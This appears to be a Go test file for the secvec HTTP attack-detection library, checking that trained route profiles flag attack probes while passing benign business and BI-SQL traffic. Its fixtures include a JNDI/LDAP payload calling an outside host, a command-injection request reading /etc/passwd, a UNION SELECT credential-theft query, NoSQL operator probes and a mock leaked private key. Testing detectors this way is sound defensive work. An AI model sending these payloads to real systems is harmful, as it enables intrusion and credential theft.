//go:build minirehs_regions && secvec_accuracy_wip

package secvec_tests

import (
	"fmt"
	"testing"

	sv "github.com/yaklang/secvec"
)

func TestBusinessDomainLatticeDynamicRouteAndContextEngine(t *testing.T) {
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace

	builder, err := sv.NewHTTPProfileBuilder(16, 64, 3)
	if err != nil {
		t.Fatal(err)
	}

	// 1. Train Route A: Strict Scalar Order Checkout API with dynamic prefixed tenant ID + integer order ID
	checkoutSamples := []struct {
		tenant, orderID, qty, amount, uid, ts, status, email string
	}{
		{"ten_9a8b7c6d5e", "1001", "2", "199.95", "550e8400-e29b-41d4-a716-446655440000", "2026-12-16T10:00:00Z", "paid", "alice@corp.example.com"},
		{"ten_1f2e3d4c5b", "1042", "5", "49.50", "6ba7b810-9dad-11d1-80b4-00c04fd430c8", "2026-12-16T11:30:00Z", "pending", "bob@corp.example.com"},
		{"ten_7c8d9e0f1a", "2988", "1", "1250.00", "f47ac10b-58cc-4372-a567-0e02b2c3d479", "2026-12-16T14:15:00Z", "shipped", "carol@corp.example.com"},
	}
	for _, s := range checkoutSamples {
		body := fmt.Sprintf(`{"qty":%s,"amount":%s,"user_uuid":%q,"created_at":%q,"status":%q,"email":%q}`,
			s.qty, s.amount, s.uid, s.ts, s.status, s.email)
		req := fmt.Sprintf("POST /api/v2/tenants/%s/orders/%s/confirm?page=%s HTTP/1.1\r\nHost: shop.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s",
			s.tenant, s.orderID, s.qty, len(body), body)
		if err := builder.ObserveTrusted([]byte(req), cfg, &w); err != nil {
			t.Fatalf("ObserveTrusted checkout failed: %v", err)
		}
	}

	// 2. Train Route B: BI Analytics SQL Console API (legitimate analytical SELECT queries)
	biQueries := []string{
		`SELECT region, COUNT(*) AS cnt FROM sales_orders WHERE status = 'paid' GROUP BY region`,
		`SELECT product_id, SUM(amount) FROM order_items WHERE year = 2026 GROUP BY product_id`,
		`SELECT customer_tier, AVG(total) FROM invoices WHERE region = 'APAC' GROUP BY customer_tier`,
	}
	for _, sqlText := range biQueries {
		body := fmt.Sprintf(`{"sql":%q," format":"table"}`, sqlText)
		req := fmt.Sprintf("POST /bi/v1/notebook/execute HTTP/1.1\r\nHost: bi.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s",
			len(body), body)
		if err := builder.ObserveTrusted([]byte(req), cfg, &w); err != nil {
			t.Fatalf("ObserveTrusted BI SQL failed: %v", err)
		}
	}

	baseProfile, err := builder.Freeze()
	if err != nil {
		t.Fatal(err)
	}
	intelProfile, err := baseProfile.WithDomainIntelligence()
	if err != nil {
		t.Fatal(err)
	}

	// Verify learned 12-class domains via dynamic route skeleton lookup!
	checkDomain := func(loc sv.ParamLocation, name string, want sv.HTTPParamDomain) {
		t.Helper()
		dom, count, ok := intelProfile.FieldDomain("POST /api/v2/tenants/ten_new999888/orders/9999/confirm", loc, name)
		if !ok || count < 3 || dom&want != want {
			t.Fatalf("FieldDomain(%s, %s): ok=%v count=%d dom=%#x (want %#x)", loc, name, ok, count, dom, want)
		}
	}
	checkDomain(sv.LocQuery, "page", sv.HTTPDomainIntID)
	checkDomain(sv.LocBody, "amount", sv.HTTPDomainFloatAmount)
	checkDomain(sv.LocBody, "user_uuid", sv.HTTPDomainUUID)
	checkDomain(sv.LocBody, "created_at", sv.HTTPDomainTimestamp)
	checkDomain(sv.LocBody, "status", sv.HTTPDomainEnumIdent)
	checkDomain(sv.LocBody, "email", sv.HTTPDomainContact)

	// 3. Valid new business transaction on unseen dynamic tenant ID & order ID -> 0 Alert, 0 Review
	validBody := `{"qty":3,"amount":88.20,"user_uuid":"123e4567-e89b-12d3-a456-426614174000","created_at":"2026-12-16T18:00:00Z","status":"paid","email":"dave@corp.example.com"}`
	validReq := fmt.Sprintf("POST /api/v2/tenants/ten_8877665544/orders/5001/confirm?page=1 HTTP/1.1\r\nHost: shop.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s",
		len(validBody), validBody)
	dValid, err := detector.DetectInto([]byte(validReq), cfg, intelProfile, &w)
	if err != nil || dValid.Alert || dValid.Review {
		t.Fatalf("valid business transaction triggered intervention: err=%v alert=%v review=%v", err, dValid.Alert, dValid.Review)
	}

	// 4. Low-context CSIC/fuzz probes ("like", "TRUE", "1'", "$ne") injected into strict IntID/UUID fields -> Caught via HTTPBehaviorDomainViolation!
	lowContextProbes := []struct {
		name string
		req  string
	}{
		{
			name: "bare_word_like_in_integer_page",
			req:  fmt.Sprintf("POST /api/v2/tenants/ten_8877665544/orders/5001/confirm?page=like HTTP/1.1\r\nHost: shop.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(validBody), validBody),
		},
		{
			name: "single_quote_probe_in_path_order_id",
			req:  fmt.Sprintf("POST /api/v2/tenants/ten_8877665544/orders/5001'/confirm?page=1 HTTP/1.1\r\nHost: shop.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(validBody), validBody),
		},
		{
			name: "nosql_operator_in_uuid_field",
			req: fmt.Sprintf("POST /api/v2/tenants/ten_8877665544/orders/5001/confirm?page=1 HTTP/1.1\r\nHost: shop.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s",
				len(`{"qty":3,"amount":88.20,"user_uuid":"$ne","created_at":"2026-12-16T18:00:00Z","status":"paid","email":"dave@corp.example.com"}`),
				`{"qty":3,"amount":88.20,"user_uuid":"$ne","created_at":"2026-12-16T18:00:00Z","status":"paid","email":"dave@corp.example.com"}`),
		},
	}
	for _, tc := range lowContextProbes {
		t.Run(tc.name, func(t *testing.T) {
			d, err := detector.DetectInto([]byte(tc.req), cfg, intelProfile, &w)
			if err != nil || !d.Alert || d.Review {
				t.Fatalf("expected strict-domain probe %s to alert: err=%v alert=%v review=%v evidence=%+v",
					tc.name, err, d.Alert, d.Review, d.Evidence)
			}
		})
	}

	// 5. BI SQL Console: coherent analytical SQL resolves without false Alert/Review, while cross-domain JNDI/INTO OUTFILE alerts!
	benignBISQL := `{"sql":"SELECT department, COUNT(*) FROM employees WHERE active = 1 GROUP BY department"," format":"table"}`
	reqBenignBI := fmt.Sprintf("POST /bi/v1/notebook/execute HTTP/1.1\r\nHost: bi.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s",
		len(benignBISQL), benignBISQL)
	dBI, err := detector.DetectInto([]byte(reqBenignBI), cfg, intelProfile, &w)
	if err != nil || dBI.Alert || dBI.Review {
		t.Fatalf("coherent BI analytical SQL triggered false intervention: alert=%v review=%v", dBI.Alert, dBI.Review)
	}

	crossDomainBI := `{"sql":"${jndi:ldap://198.51.100.9:1389/Exploit}"," format":"table"}`
	reqCrossBI := fmt.Sprintf("POST /bi/v1/notebook/execute HTTP/1.1\r\nHost: bi.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s",
		len(crossDomainBI), crossDomainBI)
	dCross, err := detector.DetectInto([]byte(reqCrossBI), cfg, intelProfile, &w)
	if err != nil || !dCross.Alert {
		t.Fatalf("cross-domain JNDI inside BI SQL route failed to alert!")
	}
}

func TestRequestResponseClosedLoopExchangeAnalysis(t *testing.T) {
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace

	// 1. Exploit Succeeded: CMDi request + uid=0(root) /etc/passwd response echo
	cmdReq := []byte("GET /diag?host=127.0.0.1;cat%20/etc/passwd%26%26id HTTP/1.1\r\nHost: ops.example.com\r\n\r\n")
	cmdResp := []byte("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\nuid=0(root) gid=0(root) groups=0(root)\nroot:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\n")
	ex1, err := detector.AnalyzeExchangeInto(cmdReq, cmdResp, cfg, nil, &w)
	if err != nil || ex1.Outcome != sv.HTTPOutcomeExploitSucceeded || ex1.TrafficClass != sv.TfcExploitSucceeded || ex1.ResponseLeaks&sv.HTTPRespLeakCommandEcho == 0 {
		t.Fatalf("expected ExploitSucceeded, got %+v err=%v", ex1, err)
	}

	// 2. Exploit Blocked: SQLi request + 403 Forbidden clean JSON denial
	sqlReq := []byte("GET /orders?id=1'%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1\r\nHost: shop.example.com\r\n\r\n")
	denyResp := []byte("HTTP/1.1 403 Forbidden\r\nContent-Type: application/json\r\n\r\n{\"error\":\"access_denied\"}")
	ex2, err := detector.AnalyzeExchangeInto(sqlReq, denyResp, cfg, nil, &w)
	if err != nil || ex2.Outcome != sv.HTTPOutcomeExploitBlocked || ex2.TrafficClass != sv.TfcExploitBlocked {
		t.Fatalf("expected ExploitBlocked, got %+v err=%v", ex2, err)
	}

	// 3. Sensitive Response Leak on benign-looking request
	cleanReq := []byte("GET /debug/config HTTP/1.1\r\nHost: app.example.com\r\n\r\n")
	leakResp := []byte("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\n-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA...\nAWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\n")
	ex3, err := detector.AnalyzeExchangeInto(cleanReq, leakResp, cfg, nil, &w)
	if err != nil || ex3.Outcome != sv.HTTPOutcomeSensitiveLeak || ex3.ResponseLeaks&sv.HTTPRespLeakSecretConfig == 0 {
		t.Fatalf("expected SensitiveLeak, got %+v err=%v", ex3, err)
	}

	// 4. Normal Business Exchange
	normReq := []byte("GET /api/products?category=books HTTP/1.1\r\nHost: shop.example.com\r\n\r\n")
	normResp := []byte("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{\"items\":[{\"id\":1,\"title\":\"Go Programming\"}]}")
	ex4, err := detector.AnalyzeExchangeInto(normReq, normResp, cfg, nil, &w)
	if err != nil || ex4.Outcome != sv.HTTPOutcomeNormalBusiness || !ex4.VerifiedRead {
		t.Fatalf("expected NormalBusiness, got %+v err=%v", ex4, err)
	}
}
